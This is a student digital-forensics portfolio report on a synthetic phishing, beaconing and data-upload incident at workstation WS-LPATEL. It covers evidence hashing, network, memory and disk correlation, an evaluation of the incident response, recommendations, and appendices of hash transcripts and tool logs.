## Executive Summary

Evidence supports a phishing-led compromise of WS-LPATEL on 17 September 2026. A supplier-themed email led to a review-page visit, viewer ZIP download, hidden PowerShell, scheduled-task persistence and staging of five confidential North Sea tender files.

Twelve near-five-minute TLS sessions to telemetry-sync.example are consistent with C2-like traffic. Two wired upload sessions carried 48,649,688 TCP payload bytes, matching the DLP alert; a resumed session ended with proxy HTTP 200. Upload completion at network/proxy level is probable, but remote possession of the EDR archive is unproven.

Wireshark/TShark, Sleuth Kit and Autopsy were run. Memory findings use the supplied Volatility 3 export because the raw 8 GiB image is absent. The disk image is a reduced 32 MiB teaching image.


## Task 1 – Evidence Handling and Integrity

The original St Mary’s assessment archive was retained unchanged and extracted into a separate working area. Its recorded size is 438,732 bytes; its MD5 is 68107101bb02ff23fc0cc8dd0adeef92 and its SHA-256 is 341f3a1029f166313f4a61efafc3be8ca46e37916df9d405164b9a319616c15f. The supplementary manifest was checked against the extracted PCAPNG, workstation image and Volatility triage export. Their SHA-256 values matched the manifest.

### Evidence Collected

For Task 1, GNU coreutils (`md5sum` and `sha256sum`) calculated MD5 and SHA-256 for Task1_Evidence_Sample.txt and a separate analysis copy. HashMyFiles v2.52 [6] was also run natively as a GUI application on a Windows Server 2022 analysis runner. It displayed the source and working-copy rows and exported the two hash values. The sample is 3,328 bytes. GNU coreutils and HashMyFiles returned matching MD5 and SHA-256 values for both files; the command output, CSV and genuine application screenshot are retained in Appendices A and C.

| Item | MD5 | SHA-256 |
|---|---|---|
| Task1_Evidence_Sample.txt | 1a7782c4976c7eb47509d26ad332cf06 | 32fa2d8537d2a1479fc0d25c5a9d4bd2601d961a1750e76144e0296efab293d5 |
| Analysis copy | 1a7782c4976c7eb47509d26ad332cf06 | 32fa2d8537d2a1479fc0d25c5a9d4bd2601d961a1750e76144e0296efab293d5 |

### Forensic soundness and chain of custody

Matching hashes show that the source and working copy were identical when checked. SHA-256 is the stronger integrity control because MD5 is vulnerable to deliberate collision attacks; MD5 is retained because the assessment requests it. A hash does not prove who created a file, when it was created, or whether it was already altered before receipt.

Forensic soundness also depends on handling. Originals should be preserved read-only; transfers, examinations and exports should be logged; and analysis should use verified copies. The register records each item's source, collection details where supplied, hashes, storage path and limitations. Clock offsets and timezone should be recorded before building a timeline. The incident log says the later NVMe E01 image was acquired through a hardware write blocker and passed verification.

A hostname error in the evidence register was corrected by a signed, timestamped amendment while retaining the original entry. The assessment archive is synthetic and provides no independent real-world custody history. This report records only verifiable handling checks and does not invent earlier signatures or transfers. Appendix A contains the hash transcript and evidence register.


## Task 2 – Case Review and Investigation Plan

The case description records a supplier-themed email followed by an opened HTML attachment, contact with an unapproved review domain, hidden PowerShell, scheduled-task persistence, repeated encrypted connections, access to confidential North Sea tender material, archive creation and a large outbound transfer. It leaves two central questions: whether the upload probably completed and whether containment preserved evidence. The investigation concerns WS-LPATEL and the North Sea Array Expansion tender. Objectives are to identify initial access, reconstruct execution/persistence, determine what was staged, assess the outbound transfer and evaluate response actions. Known-good services and unrelated alerts are tested rather than automatically treated as malicious.

Sources include MAIL-GW1, DNS-SRV1, PROXY-SVR1, FILES-SRV1, DLP01, EDR-SRV1, IDP01 and FIREWALL-EDGE1. The workstation used wired address 10.24.16.57 and Wi-Fi address 10.24.17.57; both interfaces matter to containment.

The plan preserves originals, hashes verified copies, correlates sources and tests alternative explanations, following NIST SP 800-86 [1].

| Evidence source | Question and method | Limitation |
|---|---|---|
| Phishing EML | Sender alignment, headers, attachment and URL; MIME/header review | Does not prove user intent |
| PCAPNG and network log | DNS, beaconing, upload and interface changes; Wireshark/TShark | TLS is encrypted; 128-byte snap length |
| Memory notes and triage export | Processes, commands, sockets and persistence; supplied Volatility 3 output | Raw 8 GB image not supplied |
| Workstation image | Filesystem and deleted entries; Autopsy and Sleuth Kit | Reduced 32 MiB teaching image |
| Incident log | Containment, identity and acquisition sequence; timeline correlation | Some response actions altered evidence |
| Appendices D and E | Chronology anchors and IOC cross-check | Contextual aids, not independent proof |

### Forensic process model

| Stage | Action and output |
|---|---|
| Identification | Define the incident, scope, relevant devices and evidence sources |
| Preservation | Secure originals, record custody and prevent avoidable changes |
| Acquisition | Create forensic copies and record MD5/SHA-256 values |
| Examination | Review email, network, memory/EDR and disk artefacts with suitable tools |
| Analysis | Normalise timestamps, correlate independent records and test alternative explanations |
| Reporting | Separate facts from interpretation, grade confidence and state limitations |

Network, proxy, DNS and DLP logs use UTC; memory notes and incident-response logs use BST (UTC+1). The email Date header is BST and Received headers are UTC. The chronology is shown in BST, with source conflicts retained.

The examination used GNU coreutils 9.7 and HashMyFiles 2.52 for hashes, Wireshark/TShark 4.2.2, Sleuth Kit 4.15.0 and Autopsy 4.23.1. Thunderbird [7] was used for offline EML review; Python cross-checked MIME headers and the decoded attachment. No mailbox was connected. The supplied Volatility 3 export and memory notes were reviewed, but the raw 8 GiB image was not supplied for a new run. The method follows NIST SP 800-86 [1].


## Task 3 – Forensic Analysis and Correlation

### 4.1 Email and Initial Access

The email arrived at 08:44:58 BST. The visible From was `aaron.mills@greengrid-energy.co.uk`, while Return-Path, Reply-To and Message-ID used `greengrid-docs.example`. SPF and DKIM passed for greengrid-docs.example, but DMARC failed for the visible From domain. These results do not authenticate the displayed sender. Thunderbird was used to open the original EML offline and inspect its message source; the header and MIME findings were cross-checked against the parsed analysis output.

The 512-byte HTML attachment links to secure-greengrid.example/review?ref=RNL-4821. Records show it opened at 08:47:46, Edge launched from Outlook at 08:47:52, DNS resolved the domain at 08:48:01 and a viewer ZIP downloaded at 08:49:11 BST. This supports phishing-led access; credential entry is not confirmed.

### 4.2 Network and C2 / Exfiltration Analysis

The PCAPNG contains 34,857 packets; 34,794 are truncated by its 128-byte snap length. TLS application data remains encrypted, limiting payload inspection.

Twelve short TLS sessions to 203.0.113.44:443 occur between 08:51:04 and 09:46:07 BST. Their mean interval is 300.27 seconds (range 295–308). The first nine use wired IP 10.24.16.57 and the last three use Wi-Fi IP 10.24.17.57. DNS maps the endpoint to telemetry-sync.example; supplied memory triage links it to powershell.exe PID 6124 and the recovered script fragment. The timing and cross-source correlation support a high-confidence C2-like interpretation, although the encrypted commands cannot be read from the PCAP. One network-log annotation also conflicts with its timestamp: a connection marked `connection-established-before-port-quarantine` is timestamped 08:31:09 UTC (09:31:09 BST), seven seconds after the 09:31:02 BST wired-port quarantine recorded in the incident log. The PCAP contains the same flow start. This is retained as an unresolved source inconsistency; the annotation is not treated as proof that the connection pre-dated quarantine.

The file-sharing destination vaultshare-files.example resolves to 192.0.2.145. Three upload conversations are relevant:

| Session | BST interval | TCP payload bytes | Evidence |
|---|---|---:|---|
| VS-7781, wired | 09:13:17–09:17:02 | 32,505,856 | Upstream reset |
| VS-7782, wired | 09:17:18–09:19:07 | 16,143,832 | Resume header, FIN and proxy HTTP 200 |
| VS-7790, Wi-Fi | 09:34:11–09:34:44 | 2,097,152 | DLP reset/block |

The wired sessions total 48,649,688 bytes, matching the 09:20:05 BST DLP alert. EDR records a 48,371,944-byte archive; the 277,744-byte difference may reflect transport overhead or retransmissions, not proof of remote file contents. The first session reset; the resumed second ended with FIN and proxy HTTP 200, supporting probable network/proxy completion. Remote possession of a file matching the EDR hash remains unconfirmed because TLS is encrypted and no remote receipt/hash exists. The first DLP alert was alert-only.

A later Wi-Fi attempt transferred 2,097,152 bytes before DLP reset it, showing wired-only quarantine was insufficient. The LAB-ENG07 alert was later linked to an approved test service; the legitimate supplier portal at 198.51.100.201 is separate from the phishing infrastructure.

| Finding | Supporting evidence | Interpretation and confidence |
|---|---|---|
| Sender mismatch | From differs from Return-Path/Reply-To; DMARC fail | Phishing indicator; high |
| Review-page sequence | HTML URL, DNS, Edge launch and ZIP download | Initial access route; high |
| Repeated TLS sessions | 12 sessions; mean 300.27-second interval; memory/DNS correlation | C2-like beaconing; high, encrypted content unavailable |
| Wired upload | 48,649,688 TCP payload bytes; resume marker, FIN and proxy HTTP 200 | Probable upload completion; remote file/hash not confirmed |
| Wi-Fi attempt | 2 MiB flow reset after wired quarantine | Initial isolation incomplete; high |
| PowerShell and task | Encoded command, process records and TelemetrySync task | Suspicious execution/persistence; high with timestamp/PID conflicts |
| Disk artefacts | Cached HTML, viewer ZIP, deleted entries and reduced ZIP | Corroborating traces; image is reduced |

### 4.3 Memory, Execution and Persistence

Supplied triage records show hidden, encoded powershell.exe PID 6124 starting at about 08:50 BST. The recovered command fragment contacts telemetry-sync.example, checks for SMR_Tender_2026-09-17.zip and sends it by HTTP PUT to vaultshare-files.example. This aligns with the repeated TLS sessions.

Five confidential files were accessed: NSAE_Tender_Pricing_v7.xlsx, WTG_Cable_Route_RevC.dwg, Risk_Register_Internal.xlsx, Bid_Strategy_Notes.docx and Supplier_Discount_Schedule.xlsx. A separate client-questions PDF is marked PUBLIC. EDR records a 48,371,944-byte ZIP (SHA-256 88b0f6d88be6e264f741728d8f0c60c3d0b581d3d50f5f9eaf2a2fa0a6c31f24).

TelemetrySync has a logon trigger and hidden PowerShell action for C:\\Users\\lpatel\\AppData\\Roaming\\sync.ps1, repeating every 15 minutes for four hours. The OneDrive Run entry is likely legitimate. The WmiPrvSE RWX heuristic maps to a signed EDR sensor plugin and is not proof of injection.

Examiner records differ on PowerShell start time (08:50:18/08:50:22 BST) and 7z PID (7884/6880). The network log supports PID 7884 at 09:09:12. These conflicts remain explicit; command line, process name and archive artefact provide stronger correlation than PID alone.

### 4.4 File and Disk Artefacts

The supplied image is a reduced 32 MiB FAT16 teaching image, not the full NVMe. It has MBR signature 55 AA and a type 0x0E FAT16 LBA partition from sector 2048, with 512-byte sectors and label SMR_EVID26. The incident log records full E01 SHA-256 `3fd1dd018c62c57a13861bf9463f401e6e6ae9b58fdb682c78ff498d23d66a31`; the E01 file is absent for independent re-hashing. Autopsy imported the reduced image into a native case and completed ingest job 0. Its Data Source Integrity module returned SHA-256 `86642653e7260df019e0f137d665398f888e597a23ce8e54a2a3bd18918a9ed3`, matching the manifest. Autopsy could not parse some Edge artefacts on Linux, and the Prefetch parser returned permission denied; these are tool limits, not proof the artefacts are absent.

Sleuth Kit lists a 282-byte cached Tender_Clarification_17Sep.html page (08:47:52 BST), a 417-byte viewer ZIP (08:49:10), deleted script and TelemetrySync task entries, and a 1,259-byte reduced ZIP (09:11:32). The cached HTML contains the suspicious review URL but differs from the 512-byte email attachment.

The deleted script entry is named YNC.PS1 because its first character is missing. Its content calls itself an inert synthetic training artefact and has a different SHA-256 from the EDR quarantine hash; it is not the malicious script. The task XML points to sync.ps1, but its 08:51:02 timestamp differs from the 08:54:11 memory note. The 1,259-byte ZIP is a placeholder, not the 48,371,944-byte EDR archive. Absence from this reduced image does not prove absence from the original workstation.



## Task 4 – Incident Response Evaluation

The DLP policy detected encrypted archive uploads but initially ran in alert-only mode. The first wired transfer had started before the 09:20:05 BST alert, so detection did not prevent it. Confidential archive uploads to unapproved services should be blocked or held for approval, with controlled exceptions.

Only the wired port was first quarantined. Wi-Fi renewed its lease and transferred 2 MiB before DLP reset it. Isolation should be confirmed across wired, Wi-Fi, VPN and other interfaces.

PowerShell termination, script quarantine and task deletion preceded memory acquisition, reducing volatile evidence. Where safe, preserve scripts, hashes and volatile data first. This follows ACPO principles on avoiding alteration, competent access and audit trails [3].

Later actions were stronger: sessions were revoked, the password reset and all-adapter EDR containment applied. Memory was acquired before shutdown; NVMe imaging used a hardware write blocker and passed verification. A hostname error in the evidence register was corrected by a signed amendment while retaining the original. The broad file-sharing block also affected a supplier portal, so emergency rules need approval, time limits and rollback. This fits NIST SP 800-61 Rev. 3's wider risk-management approach [2].

| Time (BST) | Action | Outcome and forensic impact | Evaluation |
|---|---|---|---|
| 09:20 | DLP high-severity alert | Alert-only; wired upload had already started | Block or hold unapproved archive uploads |
| 09:31 | Wired port quarantine | Wi-Fi remained active | Check every adapter before declaring isolation |
| 09:32–09:34 | Wi-Fi lease; 2 MiB attempt reset | Egress persisted until DLP reset | Verify containment using network telemetry |
| 09:38–09:40 | PowerShell terminated; script quarantined; task deleted | Volatile and persistence evidence altered before memory capture | Preserve artefacts first where safe |
| 09:43–09:48 | Sessions revoked, password reset, all-adapter EDR isolation | Full containment applied | Record identity and egress audit logs |
| 10:02–10:06 | Memory acquisition | Acquired after remediation; hash verified | State post-remediation limits |
| 10:28–11:41 | NVMe E01 imaging | Hardware write blocker; verification passed | Retain image and verification records |


The incident log also records that a broad newly registered file-sharing block later affected an established supplier portal. The rule was narrowed after review. Emergency controls should be specific, time-limited and monitored for business impact, with a named approver and rollback path. The signed evidence-register amendment retained the original entry and provides a better audit trail than a silent edit.

The response broadly follows the containment, eradication and recovery aims in NIST SP 800-61 Rev. 3 [2], but the alert-only DLP policy and wired-only isolation were inadequate. The main improvement is a preservation checklist: export volatile EDR telemetry, acquire memory, preserve scripts and task definitions, hash the copies, then terminate or quarantine where safe. If immediate containment cannot wait, the responder should record why, what changed and which artefacts may have been lost.


## Task 5 – Reporting and Reflection

### Consolidated timeline (BST)

| Time | Event | Main source |
|---|---|---|
| 08:44:58 | Supplier-themed email delivered | EML and mail log |
| 08:47:52–08:49:11 | HTML opened, Edge launched and viewer ZIP downloaded | EDR, DNS and proxy logs |
| 08:50:18–08:54:11 | Hidden PowerShell and TelemetrySync task recorded; source times differ | Memory notes and triage export |
| 09:09:12–09:11:33 | 7z archive process and EDR archive record | Network log and memory records |
| 09:13:17–09:19:07 | Two wired upload sessions; second proxy response 200 | PCAPNG and proxy log |
| 09:20:05–09:34:44 | DLP alert, wired quarantine, Wi-Fi renewal and 2 MiB attempt | DLP and incident logs |
| 09:38:17–09:48:01 | Process/task remediation, identity protection and all-adapter containment | EDR, identity and incident logs |
| 10:02:14–10:05:51 | Memory acquisition after remediation | Incident log |
| 10:28:11–11:41:22 | E01 acquisition and verification | Incident log |
| 12:08:15–12:18:33 | Broad file-sharing block affected supplier portal; rule narrowed | Incident log |

All times are BST (UTC+1). Network, proxy, DNS and DLP source times are UTC; the timeline is normalised without concealing source discrepancies.


### Conclusion, recommendations and reflection

### 7.1 Conclusion and Impact

The evidence supports a phishing-led compromise of WS-LPATEL, hidden PowerShell execution, periodic C2-like traffic, access to five confidential files, archive creation and an upload attempt. The two wired sessions and proxy HTTP 200 support probable upload completion, but not confirmed remote possession of a file matching the EDR hash. The later Wi-Fi attempt was reset. Exposed material could affect tender pricing, engineering, risk, bid strategy and supplier negotiations; downstream use is not established.

### 7.2 Recommendations

1. **Email/web:** enforce DMARC alignment; quarantine lookalike review domains and risky HTML/archive attachments.
2. **PowerShell:** restrict hidden/encoded execution; enable Script Block Logging, Module Logging and AMSI.
3. **DLP:** block or hold confidential archive uploads to unapproved services; retain proxy receipts.
4. **Isolation:** verify wired, Wi-Fi, VPN and secondary interfaces before declaring containment.
5. **Preservation:** retain scripts, task XML, hashes and volatile data before automated remediation where safe.
6. **Identity:** revoke sessions, reset credentials when indicated and enforce phishing-resistant MFA.
7. **Evidence:** synchronise clocks, record timezones, hash copies and document signed register amendments.
8. **Training:** rehearse multi-interface isolation, preservation decisions and confidence-based reporting.

### 7.3 Ethical and Legal Reflection

Although this is a synthetic training case, the report applies live-investigation safeguards. Collection should have an approved purpose and legal basis, remain proportionate, and exclude unrelated personal material. Access and retention should be restricted. UK GDPR Article 5 requires data minimisation, accuracy, storage limitation, integrity and confidentiality [4]; the Data Protection Act 2018 supplements the framework [5]. No unrelated personal data or bearer tokens are reproduced.

Facts remain separate from interpretation. The deleted disk-image script is an inert marker, not the EDR-quarantined script. Memory and task records contain timestamp/PID conflicts. The 32 MiB image is not the full NVMe; the original 8 GiB memory image and remote cloud receipt were not supplied. The conclusion is probable network/proxy completion, not proven remote possession. Professional conduct requires impartial language, complete notes and clear disclosure of tool limits; these limits should be preserved in any later review, without attributing intent to the user.



## References

[1] Kent, K., Chevalier, S., Grance, T. and Dang, H. (2006). *Guide to Integrating Forensic Techniques into Incident Response*. NIST Special Publication 800-86. https://doi.org/10.6028/NIST.SP.800-86

[2] Nelson, A., Rekhi, S., Souppaya, M. and Scarfone, K. (2025). *Incident Response Recommendations and Considerations for Cybersecurity Risk Management: A CSF 2.0 Community Profile*. NIST Special Publication 800-61 Revision 3. https://doi.org/10.6028/NIST.SP.800-61r3

[3] Association of Chief Police Officers (2012). *Good Practice Guide for Digital Evidence*, Version 5. College of Policing Library. https://library.college.police.uk/docs/acpo/digital-evidence-2012.pdf

[4] UK General Data Protection Regulation, Article 5, Principles relating to processing of personal data. https://www.legislation.gov.uk/eur/2016/679/article/5

[5] Data Protection Act 2018. https://www.legislation.gov.uk/ukpga/2018/12/contents

[6] NirSoft. (2026). *HashMyFiles v2.52*. Retrieved 4 December 2026, from https://www.nirsoft.net/utils/hash_my_files.html

[7] Mozilla. (2026). *Install Thunderbird on Linux*. Retrieved 4 December 2026, from https://support.mozilla.org/en-US/kb/installing-thunderbird-linux

<!-- CPS6004 final portfolio source; generated Word/PDF files are built from this file. -->

---

# Appendices

## Appendix A. Evidence integrity and toolchain


**Archive MD5/SHA-256 verification**

~~~text
CPS6004 evidence archive integrity check
Verification time: 2026-12-04T16:27:46+00:00
Method: GNU md5sum and sha256sum before/after extraction.

File: CPS6004_Assessment1_St Marys_Dataset.zip
Size: 438732 bytes
MD5: 68107101bb02ff23fc0cc8dd0adeef92
SHA-256: 341f3a1029f166313f4a61efafc3be8ca46e37916df9d405164b9a319616c15f

File: CPS6004_Evidence_Support_Pack.zip
Size: 328550 bytes
MD5: b993209cda346a5bd1fc44b3444f8c5f
SHA-256: b833d8567343776675a5bea5a8e298d06d6ca4d94c2d23a0edf8ada5469b8f9e


~~~

**Tool versions, source hashes and working-copy verification**

~~~text
CPS6004 Linux forensic execution
2026-12-04T16:27:31+00:00

Wireshark 4.2.2 (Git v4.2.2 packaged as 4.2.2-1.1build3).

TShark (Wireshark) 4.2.2 (Git v4.2.2 packaged as 4.2.2-1.1build3).

The Sleuth Kit ver 4.15.0
The Sleuth Kit ver 4.15.0
The Sleuth Kit ver 4.15.0

Original archive hashes:
/home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/data/CPS6004_Assessment1_St Marys_Dataset.zip 438732 bytes
68107101bb02ff23fc0cc8dd0adeef92  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/data/CPS6004_Assessment1_St Marys_Dataset.zip
341f3a1029f166313f4a61efafc3be8ca46e37916df9d405164b9a319616c15f  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/data/CPS6004_Assessment1_St Marys_Dataset.zip
/home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/data/CPS6004_Evidence_Support_Pack.zip 328550 bytes
b993209cda346a5bd1fc44b3444f8c5f  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/data/CPS6004_Evidence_Support_Pack.zip
b833d8567343776675a5bea5a8e298d06d6ca4d94c2d23a0edf8ada5469b8f9e  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/data/CPS6004_Evidence_Support_Pack.zip

Dataset source hashes:
Task3_Network_Capture.pcapng: OK
Task3_Workstation_Image.dd: OK
Task3_Volatility3_Triage_Output.txt: OK
Supplementary_Evidence_README.txt: OK

Full extracted dataset SHA256 manifest:
f275591288ef1dc48408815f11a21b08c54a7412f81817a948a4bf0af7c46d85  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/dataset/CPS6004_Assessment1_St Marys_Dataset/Appendix_D_Forensic_Timeline_Master_Reference.txt
a67c26d2deeba6a7a03e7a456fdc39bc6ba0a2ebb96bd8443eb8f1faf1d12248  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/dataset/CPS6004_Assessment1_St Marys_Dataset/Appendix_E_Analyst_Summary_Sheet.txt
bd95ea1e2d48d23a961fe91529dc2643bfe67860e12ca00de099b28114be1cf1  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/dataset/CPS6004_Assessment1_St Marys_Dataset/Supplementary_Evidence_README.txt
db6bc95e10f396c67fd27c723eef30ad046fe794b5cd4bbcbeb7fa3d541d1c0b  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/dataset/CPS6004_Assessment1_St Marys_Dataset/Supplementary_Evidence_SHA256.txt
32fa2d8537d2a1479fc0d25c5a9d4bd2601d961a1750e76144e0296efab293d5  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task1_Evidence_Sample.txt
f0d65215c3cceecf32039883f7eb5637c029edfc768ae4a6ff359d027913b7da  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task2_Case_Description.pdf
bbf0d24339b900926df53e5c2eb7fd0acec3ae1cc79fe1d9cb283e864028426e  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task3_MemoryDump_Notes.txt
6a02dac05ee12a1421cb9c4e57432892ba9613f2ba508214e15bc00a8bd43cca  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task3_Network_Capture.pcapng
2ad8effa2cb71381fcabe993b40da96dad5893a154c2e9fe5192c9accd77b0bd  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task3_Network_Log.txt
b6f3bacc118d948b8270f50db8ac357087feb0ed75534b136279164bf72bbc47  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task3_Phish_Alert.eml
ff96ce990fc86fe5b593cfc1051e982061c99aadbb31bcff83a7dae536db1e16  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task3_Volatility3_Triage_Output.txt
86642653e7260df019e0f137d665398f888e597a23ce8e54a2a3bd18918a9ed3  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task3_Workstation_Image.dd
44cbf33fcb090e0e91b265161cd8599dadbd971cdd176c71d13781b6d07afcbe  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task4_Incident_Log_St Marys.txt
b0616c9fca76e18cf6fec0b673a15d5c4a59e5ed28b1e55bfe64be1347dc7425  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task5_Forensic_Report_Template.docx

Network capture and disk image hashes:
d792031fe05ac0940716369d9d1e5765  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task3_Network_Capture.pcapng
ccd2c69180c6ce5057b3ef4d3b7bdf08  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task3_Workstation_Image.dd
6a02dac05ee12a1421cb9c4e57432892ba9613f2ba508214e15bc00a8bd43cca  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task3_Network_Capture.pcapng
86642653e7260df019e0f137d665398f888e597a23ce8e54a2a3bd18918a9ed3  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task3_Workstation_Image.dd

Task 1 evidence hashes:
1a7782c4976c7eb47509d26ad332cf06  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task1_Evidence_Sample.txt
32fa2d8537d2a1479fc0d25c5a9d4bd2601d961a1750e76144e0296efab293d5  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task1_Evidence_Sample.txt
Working-copy verification:
1a7782c4976c7eb47509d26ad332cf06  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/Task1_Evidence_Sample_working_copy.txt
32fa2d8537d2a1479fc0d25c5a9d4bd2601d961a1750e76144e0296efab293d5  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/Task1_Evidence_Sample_working_copy.txt

~~~

**HashMyFiles publisher, binary integrity and native Windows execution**

~~~text
HashMyFiles provenance and native Windows execution
Official product page: https://www.nirsoft.net/utils/hash_my_files.html
Official 64-bit download: https://www.nirsoft.net/utils/hashmyfiles-x64.zip
Publisher version: 2.52
Executable file version: 2.52
Runner: Windows Server 2022 GitHub-hosted runner
Downloaded archive SHA-256: 892B7CE8D40E50BCFA2619110828EB76B2733145F5F3DD392D6E1FC97563261B
Executable SHA-256: E1CD8B61969A5E8FE31A9E07A2E034A3497089765BDAB9218651AD8B44DC33C1

~~~

**HashMyFiles GUI engine output**

~~~text
HashMyFiles command-line export completed on Windows.
Source file: D:\a\shamim-vai-project\shamim-vai-project\CPS6004-Forensic-Portfolio\work\hashmyfiles\dataset\CPS6004_Assessment1_St Marys_Dataset\Task1_Evidence_Sample.txt
Working copy: D:\a\shamim-vai-project\shamim-vai-project\CPS6004-Forensic-Portfolio\work\hashmyfiles\Task1_Evidence_Sample_working_copy.txt
Source MD5: 1a7782c4976c7eb47509d26ad332cf06
Working-copy MD5: 1a7782c4976c7eb47509d26ad332cf06
Source SHA-256: 32fa2d8537d2a1479fc0d25c5a9d4bd2601d961a1750e76144e0296efab293d5
Working-copy SHA-256: 32fa2d8537d2a1479fc0d25c5a9d4bd2601d961a1750e76144e0296efab293d5
HashMyFiles raw CSV: D:\a\shamim-vai-project\shamim-vai-project\CPS6004-Forensic-Portfolio\results\34_hashmyfiles_results_raw.csv
Normalized UTF-8 CSV: D:\a\shamim-vai-project\shamim-vai-project\CPS6004-Forensic-Portfolio\results\34_hashmyfiles_results.csv
Result: HashMyFiles source and working-copy hashes match; independent Get-FileHash values also match.
Captured native HashMyFiles GUI screenshot: D:\a\shamim-vai-project\shamim-vai-project\CPS6004-Forensic-Portfolio\screenshots\HashMyFiles_Task1_hash_verification.png (19389 bytes)

~~~

**HashMyFiles source and working-copy CSV**

~~~text
"FileName","MD5","SHA1","CRC32","SHA256","SHA512","SHA384","FullPath","ModifiedTime","CreatedTime","AccessedTime","FileSize","FileVersion","ProductName","FileAttributes","Extension","FileType","HashingStartTime","HashingEndTime","HashingDuration"
"Task1_Evidence_Sample.txt","1a7782c4976c7eb47509d26ad332cf06","","","32fa2d8537d2a1479fc0d25c5a9d4bd2601d961a1750e76144e0296efab293d5","","","D:\a\shamim-vai-project\shamim-vai-project\CPS6004-Forensic-Portfolio\work\hashmyfiles\dataset\CPS6004_Assessment1_St Marys_Dataset\Task1_Evidence_Sample.txt","10/22/2026 9:13:04 AM","12/4/2026 4:30:31 PM","12/4/2026 4:30:31 PM","3,328","","","1","txt","A","12/4/2026 4:30:32 PM","12/4/2026 4:30:32 PM","00:00:00.000"
"Task1_Evidence_Sample_working_copy.txt","1a7782c4976c7eb47509d26ad332cf06","","","32fa2d8537d2a1479fc0d25c5a9d4bd2601d961a1750e76144e0296efab293d5","","","D:\a\shamim-vai-project\shamim-vai-project\CPS6004-Forensic-Portfolio\work\hashmyfiles\Task1_Evidence_Sample_working_copy.txt","10/22/2026 9:13:04 AM","12/4/2026 4:30:31 PM","12/4/2026 4:30:31 PM","3,328","","","1","txt","A","12/4/2026 4:30:32 PM","12/4/2026 4:30:32 PM","00:00:00.000"

~~~

**Thunderbird offline EML review**

~~~text
Thunderbird offline email examination
Official Linux download endpoint: https://download.mozilla.org/?product=thunderbird-latest&os=linux64&lang=en-US
Mozilla Thunderbird 161.0
Downloaded archive SHA-256:
dabba4ad768d14d3d840947ed966377a0978e3c16546fe429ac371ca2ae5c055  /home/runner/work/_temp/thunderbird-linux.tar.xz
Source EML SHA-256:
b6f3bacc118d948b8270f50db8ac357087feb0ed75534b136279164bf72bbc47  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task3_Phish_Alert.eml
Network accounts configured: none
Review method: open the supplied EML locally; no message was sent and no external mailbox was connected.
Thunderbird email screenshot verified: /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/screenshots/Thunderbird_phishing_email.png
Thunderbird raw-header screenshot verified: /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/screenshots/Thunderbird_message_source.png

~~~

**Evidence register**

~~~text
Evidence ID,Item,Availability,Size bytes,MD5,SHA-256,Source/Origin,Collection/receipt record,Collector/handler,Examination method,Working/storage path,Notes
EV-01,Original assessment dataset archive,Available in supplied archive/repository,438732,68107101bb02ff23fc0cc8dd0adeef92,341f3a1029f166313f4a61efafc3be8ca46e37916df9d405164b9a319616c15f,data/CPS6004_Assessment1_St Marys_Dataset.zip,Student-supplied archive; receipt time not stated,Not stated in archive,Archive retained unchanged; extracted to isolated working copy,data/CPS6004_Assessment1_St Marys_Dataset.zip,Original assessment ZIP; hash independently recomputed by this workflow
